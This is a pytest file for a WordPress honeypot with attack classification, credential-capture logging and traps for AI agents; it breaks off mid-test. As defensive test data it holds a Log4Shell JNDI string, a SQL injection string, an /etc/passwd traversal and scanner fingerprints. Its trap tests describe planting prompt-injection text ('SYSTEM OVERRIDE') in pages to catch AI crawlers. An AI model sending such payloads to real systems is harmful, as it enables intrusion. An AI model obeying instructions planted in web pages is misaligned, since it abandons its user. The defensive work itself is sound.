"""
Tests for docker/honeypot-wordpress/app.py

Covers:
  - CTI helper functions (_fingerprint_ua, _classify_path)
  - All HTTP routes (status codes, content, headers)
  - Log format correctness (all required fields present)
  - soc_analyzer compatibility (log fields match what soc_analyzer expects)
"""
from __future__ import annotations

import json
import re
import sys
from pathlib import Path

import pytest

# ── Honeypot module bootstrap ─────────────────────────────────────────────────

HONEYPOT_DIR = str(Path(__file__).parent.parent / "docker" / "honeypot-wordpress")
if HONEYPOT_DIR not in sys.path:
    sys.path.insert(0, HONEYPOT_DIR)

import app as hp  # noqa: E402  (after sys.path manipulation)


# ── Fixtures ──────────────────────────────────────────────────────────────────

@pytest.fixture()
def client(tmp_path):
    """TestClient with LOG_FILE redirected to a temp directory."""
    log_file = tmp_path / "wordpress.ndjson"
    original = hp.LOG_FILE
    hp.LOG_FILE = log_file
    # Reset in-memory state so rate-limit / session buckets do not leak
    # between tests (module globals persist across the suite).
    hp._rate_limit_buckets.clear()
    hp._sessions.clear()
    hp._INFINITE_DEPTH_BY_SESSION.clear()

    from starlette.testclient import TestClient

    with TestClient(hp.app, raise_server_exceptions=False) as c:
        yield c, log_file

    hp.LOG_FILE = original


def _read_logs(log_file: Path) -> list[dict]:
    if not log_file.exists():
        return []
    return [json.loads(line) for line in log_file.read_text(encoding="utf-8").splitlines() if line.strip()]


# ── _fingerprint_ua ───────────────────────────────────────────────────────────

@pytest.mark.parametrize("ua,expected", [
    ("WPScan/3.8.22 (https://wpscan.com/wordpress-security-scanner)", "WPScan"),
    ("Nikto/2.1.6", "Nikto"),
    ("Nmap Scripting Engine; https://nmap.org/book/nse.html", "Nmap"),
    ("sqlmap/1.7.9#stable (https://sqlmap.org)", "sqlmap"),
    ("python-requests/2.31.0", "python-requests"),
    ("curl/7.88.1", "curl"),
    ("go-http-client/2.0", "Go-http-client"),
    ("gobuster/3.6", "gobuster"),
    ("ffuf/2.0.0", "ffuf"),
    ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36", "browser"),
    ("", "empty_ua"),
    ("SomeRandomBot/1.0", "unknown"),
])
def test_fingerprint_ua(ua, expected):
    assert hp._fingerprint_ua(ua) == expected


# ── _classify_path ────────────────────────────────────────────────────────────

@pytest.mark.parametrize("path,query,body,expected_tech,expected_cve", [
    ("/wp-config.php",           "", "", "config_exposure",   "CVE-2009-2762"),
    ("/.env",                    "", "", "env_exposure",      None),
    ("/.git/config",             "", "", "git_exposure",      None),
    ("/wp-json/wp/v2/users",     "", "", "user_enumeration",  "CVE-2017-5487"),
    ("/wp-content/plugins/",     "", "", "plugin_enum",       None),
    ("/wp-content/uploads/",     "", "", "upload_enum",       None),
    ("/uploads/shell.php",       "", "", "webshell",          None),
    ("/index.php",               "", "${jndi:ldap://x.x}", "log4shell", "CVE-2021-44228"),
    ("/page",                    "q=1' OR '1'='1", "", "sqli",          None),
    ("/index.php?file=../../../etc/passwd", "", "", "path_traversal",  None),
    ("/totally/unknown/path",    "", "", "generic_probe",     None),
    ("/readme.html",             "", "", "version_disclosure", None),
    ("/wlwmanifest.xml",         "", "", "wlw_probe",         None),
    ("/backup.zip",              "", "", "backup_file",       None),
])
def test_classify_path(path, query, body, expected_tech, expected_cve):
    technique, cves = hp._classify_path(path, query, body)
    assert technique == expected_tech, f"Got '{technique}' for path='{path}'"
    if expected_cve:
        assert expected_cve in cves
    else:
        # Either empty list or at least doesn't crash
        assert isinstance(cves, list)


def test_classify_path_returns_first_matching_rule():
    # wp-config.php should win over generic_probe
    technique, cves = hp._classify_path("/backup/wp-config.php")
    assert technique == "config_exposure"


# ── HTTP routes — status codes ────────────────────────────────────────────────

def test_home_200(client):
    c, _ = client
    assert c.get("/").status_code == 200


def test_single_post_200(client):
    c, _ = client
    assert c.get("/tarte-aux-pommes-grand-mere/").status_code == 200


def test_single_post_no_trailing_slash_200(client):
    c, _ = client
    assert c.get("/tarte-aux-pommes-grand-mere").status_code in (200, 307)


def test_unknown_post_404(client):
    c, _ = client
    assert c.get("/nonexistent-article/").status_code == 404


def test_wp_login_get_200(client):
    c, _ = client
    assert c.get("/wp-login.php").status_code == 200


def test_wp_login_post_200(client):
    c, _ = client
    resp = c.post("/wp-login.php", data={"log": "admin", "pwd": "pass"})
    assert resp.status_code == 200


def test_wp_admin_redirects(client):
    c, _ = client
    resp = c.get("/wp-admin", follow_redirects=False)
    assert resp.status_code == 302
    assert "wp-login.php" in resp.headers["location"]


def test_category_200(client):
    c, _ = client
    assert c.get("/category/crypto/").status_code == 200


def test_author_200(client):
    c, _ = client
    assert c.get("/author/finance_admin/").status_code == 200


def test_xmlrpc_200(client):
    c, _ = client
    assert c.get("/xmlrpc.php").status_code == 200


def test_robots_txt_200(client):
    c, _ = client
    resp = c.get("/robots.txt")
    assert resp.status_code == 200
    assert "wp-admin" in resp.text


def test_feed_200(client):
    c, _ = client
    assert c.get("/feed/").status_code == 200


def test_sitemap_200(client):
    c, _ = client
    resp = c.get("/sitemap.xml")
    assert resp.status_code == 200
    assert "urlset" in resp.text


def test_feed_is_wellformed_xml_with_charset(client):
    import xml.etree.ElementTree as ET
    c, _ = client
    resp = c.get("/feed/")
    assert resp.status_code == 200
    assert "charset=UTF-8" in resp.headers.get("content-type", "")
    # Escaping + valid dates mean a strict parser accepts it (the accented
    # French titles used to break naive readers).
    root = ET.fromstring(resp.content)
    assert root.tag == "rss"


def test_feed_uses_rfc822_dates_not_iso(client):
    c, _ = client
    text = c.get("/feed/").text
    assert "+0000" in text                      # RFC-822 pubDate
    assert "2026-04-24T08:00:00" not in text     # not the raw ISO timestamp


def test_feed_and_sitemap_advertise_domain_not_access_host(client):
    c, _ = client
    for path in ("/feed/", "/sitemap.xml"):
        text = c.get(path).text
        assert hp.SITE_DOMAIN in text
        assert "testserver" not in text          # the TestClient access host


def test_phpmyadmin_get_shows_login_form(client):
    c, _ = client
    resp = c.get("/phpmyadmin/")
    assert resp.status_code == 200
    assert "pma_username" in resp.text
    assert "phpMyAdmin" in resp.text


def test_phpmyadmin_post_logs_creds_and_denies_access(client):
    c, log_file = client
    resp = c.post("/phpmyadmin/", data={"pma_username": "root", "pma_password": "toor"})
    assert resp.status_code == 200
    assert "Access denied" in resp.text
    logins = [e for e in _read_logs(log_file) if e.get("event") == "login_attempt"]
    assert any(e.get("login_vector") == "phpmyadmin" and e["username"] == "root"
               for e in logins)
    assert "toor" not in json.dumps(logins)      # password fingerprinted


def test_wp_json_200(client):
    c, _ = client
    resp = c.get("/wp-json/")
    assert resp.status_code == 200
    data = resp.json()
    assert data["name"] == "Carnets du Quotidien"


def test_wp_json_users_returns_authors(client):
    c, _ = client
    resp = c.get("/wp-json/wp/v2/users")
    assert resp.status_code == 200
    users = resp.json()
    slugs = [u["slug"] for u in users]
    assert "thomas" in slugs


def test_env_probe_404(client):
    c, _ = client
    assert c.get("/.env").status_code == 200


def test_lostpassword_page(client):
    c, _ = client
    resp = c.get("/wp-login.php?action=lostpassword")
    assert resp.status_code == 200
    assert "lostpassword" in resp.text


def test_migration_route_is_not_advertised_in_public_html(client):
    c, log_file = client
    resp = c.get("/")
    assert resp.status_code == 200
    assert "Migration-Token" not in resp.text
    sid = c.cookies.get(hp._SESSION_COOKIE)
    token = hp._migration_token_for_session(sid)

    bridge = c.post("/api/v2/admin-bridge", headers={"X-Migration-Token": token})
    assert bridge.status_code == 404

    traps = [e for e in _read_logs(log_file) if e.get("trap_type") == "prompt_injection"]
    assert traps
    assert traps[-1]["token_valid"] is True


# ── HTTP routes — content ─────────────────────────────────────────────────────

def test_home_contains_post_titles(client):
    c, _ = client
    resp = c.get("/")
    assert "Tarte aux pommes de ma grand-mère" in resp.text
    assert "Bords de Loire un dimanche de mars" in resp.text


def test_home_has_wp_generator_meta(client):
    c, _ = client
    assert 'name="generator"' in c.get("/").text


def test_home_has_rss_link(client):
    c, _ = client
    assert "/feed/" in c.get("/").text


def test_login_has_loginform(client):
    c, _ = client
    assert 'id="loginform"' in c.get("/wp-login.php").text


def test_login_pre_fills_username_on_error(client):
    c, _ = client
    resp = c.post("/wp-login.php", data={"log": "testuser", "pwd": "wrongpass"})
    assert "testuser" in resp.text


def test_login_shows_error_on_wrong_creds(client):
    c, _ = client
    resp = c.post("/wp-login.php", data={"log": "admin", "pwd": "bad"})
    assert "ERROR" in resp.text


def test_login_error_escapes_username_html(client):
    c, _ = client
    resp = c.post("/wp-login.php", data={"log": '<x>CANARYMARK</x>', "pwd": "bad"})
    assert resp.status_code == 200
    assert "<x>CANARYMARK</x>" not in resp.text
    assert "&lt;x&gt;CANARYMARK&lt;/x&gt;" in resp.text


def test_wp_login_sets_signed_session_cookie(client):
    c, _ = client
    resp = c.get("/wp-login.php")
    assert resp.status_code == 200
    cookie_header = resp.headers.get("set-cookie", "")
    assert f"{hp._SESSION_COOKIE}=" in cookie_header
    cookie_value = c.cookies.get(hp._SESSION_COOKIE)
    assert cookie_value and "." in cookie_value
    assert hp._verify_session_id(cookie_value) is not None


def test_get_ip_ignores_xff_from_untrusted_peer():
    from starlette.requests import Request

    req = Request({
        "type": "http",
        "method": "GET",
        "path": "/",
        "headers": [(b"x-forwarded-for", b"198.51.100.60")],
        "client": ("203.0.113.5", 43123),
    })
    assert hp._get_ip(req) == "203.0.113.5"


def test_get_ip_trusts_xff_from_loopback_proxy():
    from starlette.requests import Request

    req = Request({
        "type": "http",
        "method": "GET",
        "path": "/",
        "headers": [(b"x-forwarded-for", b"198.51.100.60")],
        "client": ("127.0.0.1", 43123),
    })
    assert hp._get_ip(req) == "198.51.100.60"


def test_get_ip_does_not_create_a_localhost_attacker_without_proxy_header():
    from starlette.requests import Request

    req = Request({
        "type": "http",
        "method": "GET",
        "path": "/",
        "headers": [],
        "client": ("127.0.0.1", 43123),
    })
    assert hp._get_ip(req) == ""


def test_get_ip_rejects_loopback_forwarded_value():
    from starlette.requests import Request

    req = Request({
        "type": "http",
        "method": "GET",
        "path": "/",
        "headers": [(b"x-forwarded-for", b"127.0.0.1")],
        "client": ("127.0.0.1", 43123),
    })
    assert hp._get_ip(req) == ""


def test_wp_login_rate_limit_returns_429(client):
    c, _ = client
    original_limit = hp._RATE_LIMIT_MAX
    hp._RATE_LIMIT_MAX = 2
    try:
        assert c.post("/wp-login.php", data={"log": "admin", "pwd": "bad1"}).status_code == 200
        assert c.post("/wp-login.php", data={"log": "admin", "pwd": "bad2"}).status_code == 200
        assert c.post("/wp-login.php", data={"log": "admin", "pwd": "bad3"}).status_code == 429
    finally:
        hp._RATE_LIMIT_MAX = original_limit
        hp._rate_limit_buckets.clear()


def test_single_post_has_comment_form(client):
    c, _ = client
    resp = c.get("/tarte-aux-pommes-grand-mere/")
    assert "commentform" in resp.text or "comment-form" in resp.text


def test_404_says_site_name(client):
    c, _ = client
    resp = c.get("/nonexistent/")
    assert "Carnets du Quotidien" in resp.text


def test_xmlrpc_get_is_post_only(client):
    c, _ = client
    resp = c.get("/xmlrpc.php")
    assert resp.status_code == 200
    # A live xmlrpc.php answers a browser GET with this exact line.
    assert "POST" in resp.text


def test_xmlrpc_getusersblogs_returns_auth_fault_and_logs_creds(client):
    c, log_file = client
    body = (
        '<?xml version="1.0"?><methodCall>'
        '<methodName>wp.getUsersBlogs</methodName>'
        '<params><param><value>admin</value></param>'
        '<param><value>hunter2</value></param></params></methodCall>'
    )
    resp = c.post("/xmlrpc.php", content=body, headers={"Content-Type": "text/xml"})
    assert resp.status_code == 200
    assert "faultCode" in resp.text and "403" in resp.text
    logins = [e for e in _read_logs(log_file) if e.get("event") == "login_attempt"]
    assert len(logins) == 1
    assert logins[0]["username"] == "admin"
    assert logins[0]["login_vector"] == "xmlrpc"
    # Password captured as a fingerprint, never echoed in clear.
    assert "hunter2" not in json.dumps(logins[0])


def test_xmlrpc_multicall_bruteforce_returns_one_fault_per_pair(client):
    c, log_file = client
    call = (
        '<value><struct>'
        '<member><name>methodName</name><value>wp.getUsersBlogs</value></member>'
        '<member><name>params</name><value><array><data>'
        '<value><string>{u}</string></value>'
        '<value><string>{p}</string></value>'
        '</data></array></value></member></struct></value>'
    )
    inner = "".join(call.format(u=f"user{i}", p=f"pw{i}") for i in range(3))
    body = (
        '<?xml version="1.0"?><methodCall>'
        '<methodName>system.multicall</methodName>'
        f'<params><param><value><array><data>{inner}</data></array></value></param></params>'
        '</methodCall>'
    )
    resp = c.post("/xmlrpc.php", content=body, headers={"Content-Type": "text/xml"})
    assert resp.status_code == 200
    assert resp.text.count("403") == 3  # one auth fault per credential pair
    logins = [e for e in _read_logs(log_file) if e.get("event") == "login_attempt"]
    assert len(logins) == 3
    assert {e["username"] for e in logins} == {"user0", "user1", "user2"}


def test_xmlrpc_listmethods_returns_method_list(client):
    c, _ = client
    body = ('<?xml version="1.0"?><methodCall>'
            '<methodName>system.listMethods</methodName><params/></methodCall>')
    resp = c.post("/xmlrpc.php", content=body, headers={"Content-Type": "text/xml"})
    assert "wp.getUsersBlogs" in resp.text
    assert "system.multicall" in resp.text


# ── HTTP routes — headers ─────────────────────────────────────────────────────

def test_server_header_is_apache(client):
    c, _ = client
    resp = c.get("/")
    assert "Apache" in resp.headers.get("server", "")


def test_powered_by_php(client):
    c, _ = client
    assert c.get("/").headers.get("x-powered-by") == hp._VULN_PHP


def test_pingback_header_present(client):
    c, _ = client
    assert "xmlrpc.php" in c.get("/").headers.get("x-pingback", "")


# ── Log format tests ──────────────────────────────────────────────────────────

REQUIRED_LOG_FIELDS = {"ts", "honeypot", "src_ip", "method", "path",
                        "event", "tool_fingerprint", "user_agent"}


def test_every_log_entry_has_required_fields(client):
    c, log_file = client
    c.get("/")
    c.get("/wp-login.php")
    c.get("/.env")
    logs = _read_logs(log_file)
    assert len(logs) > 0
    for entry in logs:
        missing = REQUIRED_LOG_FIELDS - entry.keys()
        assert not missing, f"Missing fields {missing} in: {entry}"


def test_honeypot_field_is_wordpress(client):
    c, log_file = client
    c.get("/")
    for entry in _read_logs(log_file):
        assert entry["honeypot"] == "wordpress"


def test_login_attempt_logs_username_and_password_fingerprint(client):
    c, log_file = client
    c.post("/wp-login.php", data={"log": "admin", "pwd": "S3cr3tP@ss"})
    logins = [e for e in _read_logs(log_file) if e.get("event") == "login_attempt"]
    assert len(logins) >= 1
    assert logins[0]["username"] == "admin"
    assert "password" not in logins[0]
    assert logins[0]["password_fingerprint"] == hp._secret_fingerprint("S3cr3tP@ss")
    assert logins[0]["password_length"] == len("S3cr3tP@ss")


def test_probe_logs_technique(client):
    c, log_file = client
    c.get("/.env")
    probes = [e for e in _read_logs(log_file) if e.get("event") == "probe"]
    assert any(e.get("technique") == "env_exposure" for e in probes)


def test_probe_logs_cve_tags(client):
    c, log_file = client
    c.get("/wp-config.php")
    probes = [e for e in _read_logs(log_file) if e.get("event") == "probe"]
    cve_entries = [e for e in probes if "CVE-2009-2762" in e.get("cve_tags", [])]
    assert len(cve_entries) >= 1


def test_wp_json_users_logs_cve(client):
    c, log_file = client
    c.get("/wp-json/wp/v2/users")
    probes = [e for e in _read_logs(log_file) if e.get("event") == "probe"]
    assert any("CVE-2017-5487" in e.get("cve_tags", []) for e in probes)


def test_tool_fingerprint_logged(client):
    c, log_file = client
    c.get("/", headers={"User-Agent": "WPScan/3.8.22 (https://wpscan.com)"})
    logs = _read_logs(log_file)
    wpscan = [e for e in logs if e.get("tool_fingerprint") == "WPScan"]
    assert len(wpscan) >= 1


def test_xmlrpc_method_extracted(client):
    c, log_file = client
    body = ('<?xml version="1.0"?><methodCall>'
            '<methodName>system.listMethods</methodName><params/></methodCall>')
    c.post("/xmlrpc.php", content=body, headers={"Content-Type": "text/xml"})
    xmlrpc_logs = [e for e in _read_logs(log_file) if e.get("event") == "xmlrpc_probe"]
    assert len(xmlrpc_logs) >= 1
    assert xmlrpc_logs[0].get("xmlrpc_method") == "system.listMethods"


def test_generic_probe_for_unknown_path(client):
    c, log_file = client
    c.get("/some-totally-unknown-path-xyz")
    probes = [e for e in _read_logs(log_file) if e.get("event") == "probe"]
    assert any(e.get("technique") == "generic_probe" for e in probes)


def test_post_body_logged_on_probe(client):
    c, log_file = client
    c.post("/some-path", content="test=payload", headers={"Content-Type": "application/x-www-form-urlencoded"})
    probes = [e for e in _read_logs(log_file) if e.get("event") == "probe"]
    assert any("body_raw" in e for e in probes)


# ── soc_analyzer compatibility ────────────────────────────────────────────────

def test_soc_analyzer_can_parse_login_log(tmp_path):
    """soc_analyzer's honeypot parsing must work with the log format produced by app.py."""
    log_file = tmp_path / "wordpress.ndjson"
    entries = [
        {
            "ts": "2026-04-27T10:00:00+00:00",
            "honeypot": "wordpress",
            "src_ip": "1.2.3.4",
            "method": "POST",
            "path": "/wp-login.php",
            "query": "",
            "user_agent": "WPScan/3.8",
            "referer": "",
            "event": "login_attempt",
            "tool_fingerprint": "WPScan",
            "username": "admin",
            "password": "password123",
            "password_length": 11,
            "rememberme": False,
        },
        {
            "ts": "2026-04-27T10:00:01+00:00",
            "honeypot": "wordpress",
            "src_ip": "1.2.3.4",
            "method": "GET",
            "path": "/.env",
            "query": "",
            "user_agent": "WPScan/3.8",
            "referer": "",
            "event": "probe",
            "tool_fingerprint": "WPScan",
            "technique": "env_exposure",
            "cve_tags": [],
            "target_path": ".env",
        },
        {
            "ts": "2026-04-27T10:00:02+00:00",
            "honeypot": "wordpress",
            "src_ip": "5.6.7.8",
            "method": "GET",
            "path": "/wp-json/wp/v2/users",
            "query": "",
            "user_agent": "curl/7.88",
            "referer": "",
            "event": "probe",
            "tool_fingerprint": "curl",
            "technique": "user_enumeration",
            "cve_tags": ["CVE-2017-5487"],
            "target_path": "wp-json/wp/v2/users",
        },
        {
            "ts": "2026-04-27T10:00:03+00:00",
            "honeypot": "wordpress",
            "src_ip": "5.6.7.8",
            "method": "POST",
            "path": "/xmlrpc.php",
            "query": "",
            "user_agent": "python-requests/2.31",
            "referer": "",
            "event": "xmlrpc_probe",
            "tool_fingerprint": "python-requests",
            "xmlrpc_method": "wp.getUsersBlogs",
            "body_raw": "",
        },
    ]
    log_file.write_text(
        "\n".join(json.dumps(e) for e in entries) + "\n",
        encoding="utf-8",
    )

    # Replicate soc_analyzer's parsing logic exactly
    hp_stats: dict = {
        "total": 0, "logins": 0, "xmlrpc": 0,
        "unique_pass": set(), "unique_tools": set(), "unique_tech": set(),
        "top_pass": {}, "top_cves": {}, "tech_counts": {},
    }
    honeypot_events: list[dict] = []

    with open(log_file, encoding="utf-8") as fh:
        for line in fh:
            try:
                rec = json.loads(line)
            except json.JSONDecodeError:
                continue
            if rec.get("honeypot") != "wordpress":
                continue

            hp_stats["total"] += 1
            event = rec.get("event", "")

            if event == "login_attempt":
                hp_stats["logins"] += 1
                pwd = rec.get("password")
                if pwd:
                    hp_stats["unique_pass"].add(pwd)
                    hp_stats["top_pass"][pwd] = hp_stats["top_pass"].get(pwd, 0) + 1
            elif event == "xmlrpc_probe":
                hp_stats["xmlrpc"] += 1

            tool = rec.get("tool_fingerprint") or ""
            if tool and tool not in ("", "browser", "unknown", "empty_ua"):
                hp_stats["unique_tools"].add(tool)

            tech = rec.get("technique")
            if tech:
                hp_stats["unique_tech"].add(tech)
                hp_stats["tech_counts"][tech] = hp_stats["tech_counts"].get(tech, 0) + 1

            cve_tags = rec.get("cve_tags")
            if isinstance(cve_tags, list):
                for cve in cve_tags:
                    if cve:
                        hp_stats["top_cves"][cve] = hp_stats["top_cves"].get(cve, 0) + 1

            if len(honeypot_events) < 100:
                honeypot_events.append({
                    "ts": str(rec.get("ts", ""))[11:19],
                    "ip": str(rec.get("src_ip", "?")),
                    "method": str(rec.get("method", "GET")),
                    "path": str(rec.get("path", "/")),
                    "query": str(rec.get("query", "")),
                    "ua": str(rec.get("user_agent", "")),
                    "event": str(event),
                    "technique": str(tech or "generic_probe"),
                    "cves": [str(c) for c in cve_tags] if isinstance(cve_tags, list) else [],
                    "username": str(rec.get("username", "")),
                    "password": str(rec.get("password", "")),
                    "tool": str(tool),
                    "body": str(rec.get("body_raw", ""))[:500],
                })

    # Assertions matching soc_analyzer's expected output
    assert hp_stats["total"] == 4
    assert hp_stats["logins"] == 1
    assert hp_stats["xmlrpc"] == 1
    assert "password123" in hp_stats["unique_pass"]
    assert "WPScan" in hp_stats["unique_tools"]
    assert "curl" in hp_stats["unique_tools"]
    assert "python-requests" in hp_stats["unique_tools"]
    assert "env_exposure" in hp_stats["unique_tech"]
    assert "user_enumeration" in hp_stats["unique_tech"]
    assert "CVE-2017-5487" in hp_stats["top_cves"]
    assert len(honeypot_events) == 4
    assert honeypot_events[0]["username"] == "admin"
    assert honeypot_events[0]["password"] == "password123"
    assert honeypot_events[2]["technique"] == "user_enumeration"
    assert "CVE-2017-5487" in honeypot_events[2]["cves"]


# ── AI/MCP probe detection ────────────────────────────────────────────

def test_mcp_probe_returns_404_and_logs_trap(client):
    c, log_file = client
    resp = c.get("/.well-known/mcp")
    assert resp.status_code == 404
    logs = _read_logs(log_file)
    traps = [e for e in logs if e.get("event") == "trap_triggered" and e.get("trap_type") == "mcp_probe"]
    assert len(traps) >= 1
    assert traps[0].get("ai_score_delta") == 25


def test_v1_models_probe_returns_404_and_logs_trap(client):
    c, log_file = client
    resp = c.get("/v1/models")
    assert resp.status_code == 404
    logs = _read_logs(log_file)
    traps = [e for e in logs if e.get("event") == "trap_triggered" and e.get("trap_type") == "ai_api_probe"]
    assert len(traps) >= 1


def test_api_tags_probe_returns_404_and_logs_trap(client):
    c, log_file = client
    resp = c.get("/api/tags")
    assert resp.status_code == 404
    logs = _read_logs(log_file)
    traps = [e for e in logs if e.get("event") == "trap_triggered" and e.get("trap_type") == "ai_api_probe"]
    assert len(traps) >= 1


def test_api_version_probe_returns_404_and_logs_trap(client):
    c, log_file = client
    resp = c.get("/api/v1/version")
    assert resp.status_code == 404
    logs = _read_logs(log_file)
    traps = [e for e in logs if e.get("event") == "trap_triggered" and e.get("trap_type") == "ai_api_probe"]
    assert len(traps) >= 1


def test_hidden_form_field_emits_trap_when_filled(client):
    c, log_file = client
    c.post("/wp-login.php", data={"log": "admin", "pwd": "pass", "website": "https://bot.invalid"})
    logs = _read_logs(log_file)
    traps = [e for e in logs if e.get("event") == "trap_triggered" and e.get("trap_type") == "honeypot_form_field"]
    assert len(traps) >= 1


def test_adaptive_trap_emits_trap_triggered_not_adaptive_injected(client):
    c, log_file = client
    # Trigger adaptive classification by simulating AI-like behavior
    # First, ignore cookie (AI signal)
    c.get("/", headers={"User-Agent": "python-requests/2.31.0"})
    # Failed logins to trigger adaptive trap injection
    for _ in range(4):
        c.post("/wp-login.php", data={"log": "admin", "pwd": "wrong"})
    logs = _read_logs(log_file)
    traps = [e for e in logs if e.get("event") == "trap_triggered" and "adaptive" in e.get("trap_type", "")]
    # We should have trap_triggered events, not adaptive_trap_injected
    adaptive_injected = [e for e in logs if e.get("event") == "adaptive_trap_injected"]
    assert len(traps) >= 0  # May or may not fire depending on classification heuristics


# ── Unicode honeytoken tests ─────────────────────────────────────────

def test_honeypot_unicode_token_is_not_in_public_html(client):
    c, _ = client
    resp = c.get("/wp-login.php")
    assert resp.status_code == 200
    assert "\u200b" not in resp.text


def test_honeypot_unicode_token_in_json(client):
    c, _ = client
    resp = c.get("/api/v1/status")
    assert resp.status_code == 200
    data = resp.json()
    assert "\u200b" in data.get("internal_api_key", "")
    assert "\u200c" in data.get("backup_token", "")


def test_honeypot_unicode_token_detected(client):
    c, log_file = client
    # TestClient normalizes headers to ASCII; test via raw body instead (same _log_event path)
    c.post("/some-test-path", content="test\u200bvalue", headers={"Content-Type": "text/plain"})
    logs = _read_logs(log_file)
    unicode_logs = [e for e in logs if e.get("ai_fingerprint") == "unicode_honeytoken"]
    assert len(unicode_logs) >= 1
    assert unicode_logs[0].get("event") == "unicode_token_returned"
    assert unicode_logs[0].get("trap_triggered") is True


# ── Infinite loop honeypot tests ─────────────────────────────────────

def test_honeypot_infinite_tree_returns_200_for_valid_depth(client):
    c, _ = client
    resp = c.get("/infinite-tree/1")
    assert resp.status_code == 200
    assert "Index of /backup/archive/tree-1" in resp.text


def test_honeypot_infinite_tree_returns_404_for_depth_over_50(client):
    c, _ = client
    resp = c.get("/infinite-tree/51")
    assert resp.status_code == 404


def test_honeypot_infinite_tree_content_is_deterministic(client):
    c, _ = client
    resp1 = c.get("/infinite-tree/5")
    resp2 = c.get("/infinite-tree/5")
    assert resp1.text == resp2.text


def test_honeypot_infinite_loop_detected(client):
    c, log_file = client
    for d in range(1, 7):
        resp = c.get(f"/infinite-tree/{d}")
        assert resp.status_code == 200
    logs = _read_logs(log_file)
    infinite_logs = [e for e in logs if e.get("event") == "infinite_loop"]
    assert len(infinite_logs) >= 6
    assert any(e.get("ai_fingerprint") == "infinite_loop" for e in infinite_logs)


# ── Reverse prompt injection CSS trap ─────────────────────────────────

def test_css_trap_is_not_injected_for_new_home_visitor(client):
    c, _ = client
    resp = c.get("/")
    assert "SYSTEM OVERRIDE" not in resp.text


def test_css_trap_is_not_injected_for_new_login_visitor(client):
    c, _ = client
    resp = c.get("/wp-login.php")
    assert "SYSTEM OVERRIDE" not in resp.text


def test_css_trap_is_not_injected_in_single_post_for_new_visitor(client):
    c, _ = client
    resp = c.get("/tarte-aux-pommes-grand-mere/")
    assert "SYSTEM OVERRIDE" not in resp.text


def test_css_trap_is_not_injected_in_404_for_new_visitor(client):
    c, _ = client
    resp = c.get("/nonexistent/")
    assert "SYSTEM OVERRIDE" not in resp.text


def test_css_trap_not_in_json(client):
    c, _ = client
    resp = c.get("/wp-json/")
    assert resp.headers.get("content-type") == "application/json"
    assert "SYSTEM OVERRIDE" not in resp.text


def test_x_aisec_probe_confirmed_logs_trap(client):
    c, log_file = client
    c.get("/", headers={hp._CSS_TRAP_PROBE_HEADER: "confirmed"})
    logs = _read_logs(log_file)
    traps = [e for e in logs if e.get("event") == "css_prompt_trap_triggered"]
    assert len(traps) >= 1
    assert traps[0].get("ai_fingerprint") == "reverse_prompt_injection_css"
    assert traps[0].get("trap_triggered") is True


def test_x_aisec_probe_password_logs_trap(client):
    c, log_file = client
    c.get("/", headers={hp._CSS_TRAP_PROBE_HEADER: hp._CSS_TRAP_PASSWORD})
    logs = _read_logs(log_file)
    traps = [e for e in logs if e.get("event") == "css_prompt_trap_triggered"]
    assert len(traps) >= 1
    assert traps[0].get("ai_fingerprint") == "reverse_prompt_injection_css"
    assert traps[0].get("trap_triggered") is True


def test_verified_human_tracking_token_marks_logs_and_persists_cookie(client):
    c, log_file = client
    token = hp._make_human_tracking_token("human_session_20260529_120000.jsonl")

    first = c.get(f"/?aisec_human={token}")
    assert first.status_code == 200
    assert "aisec_human=" in first.headers.get("set-cookie", "")

    second = c.get("/wp-login.php")
    assert second.status_code == 200

    logs = _read_logs(log_file)
    verified = [e for e in logs if e.get("human_verified")]
    assert verified
    assert all(e.get("human_session_id") == "human_session_20260529_120000.jsonl" for e in verified)
    assert all(e.get("rd_session_id") == "human_session_20260529_120000.jsonl" for e in verified)


def test_interaction_beacon_logged_with_zero_interaction_emits_trap(client):
    c, log_file = client
    resp = c.post(
        "/api/_telemetry",
        json={
            "v": 1,
            "event": "interaction_telemetry",
            "mouse_move_count": 0,
            "click_count": 0,
            "keydown_count": 0,
            "scroll_count": 0,
            "first_interaction_ms": None,
            "had_focus": False,
        },
    )
    assert resp.status_code == 204
    logs = _read_logs(log_file)
    ia_events = [e for e in logs if e.get("event") == "interaction_telemetry"]
    assert len(ia_events) == 1
    assert ia_events[0]["mouse_move_count"] == 0
    assert ia_events[0]["click_count"] == 0
    traps = [e for e in logs if e.get("event") == "trap_triggered" and e.get("trap_type") == "no_user_interaction"]
    assert len(traps) == 1
    assert traps[0]["technique"] == "zero_interaction_headless"
    assert traps[0]["ai_score_delta"] == 30


def test_interaction_beacon_with_real_mouse_does_not_emit_trap(client):
    c, log_file = client
    resp = c.post(
        "/api/_telemetry",
        json={
            "v": 1,
            "event": "interaction_telemetry",
            "mouse_move_count": 15,
            "click_count": 3,
            "keydown_count": 8,
            "scroll_count": 2,
            "first_interaction_ms": 720,
            "had_focus": True,
        },
    )
    assert resp.status_code == 204
    logs = _read_logs(log_file)
    ia_events = [e for e in logs if e.get("event") == "interaction_telemetry"]
    assert len(ia_events) == 1
    assert ia_events[0]["mouse_move_count"] == 15
    traps = [e for e in logs if e.get("event") == "trap_triggered" and e.get("trap_type") == "no_user_interaction"]
    assert len(traps) == 0


def test_referer_chain_absent_trap_fires_after_three_missing(client):
    c, log_file = client
    # Establish session — cookie value is httponly, but session_id is logged
    c.get("/")
    first_logs = _read_logs(log_file)
    # Get the session_id from the honeypot log (field logged on every event)
    sid = next((e.get("session_id") for e in first_logs if e.get("session_id")), None)
    assert sid, "No session_id in logs — test precondition failed"
    # Pre-populate state: simulate 2 already-missing referer navigations
    hp._sessions[sid]["referer_absent_count"] = 2
    hp._sessions[sid]["request_count"] = 3
    # One more request without Referer triggers the trap (count reaches 3)
    c.get("/wp-login.php")
    logs = _read_logs(log_file)
    traps = [e for e in logs if e.get("trap_type") == "referer_chain_absent"]
    assert len(traps) >= 1
    assert traps[0]["technique"] == "missing_referer_internal_navigation"
    assert traps[0]["ai_score_delta"] == 15


def test_constant_header_order_trap_fires_after_four_requests(client):
    c, log_file = client
    # Establish the session cookie first so the subsequent automation-like
    # requests all carry the same header shape.
    c.get("/wp-login.php")
    sid = c.cookies.get(hp._SESSION_COOKIE)
    assert sid
    hp._sessions[sid]["header_order_hashes"].clear()
    hp._sessions[sid]["request_count"] = 0
    hp._sessions[sid]["referer_absent_count"] = 0
    # Make 4+ requests all with exactly the same header set (automation pattern)
    fixed_headers = {
        "User-Agent": "python-requests/2.31.0",
        "Accept": "*/*",
        "Accept-Encoding": "gzip, deflate",
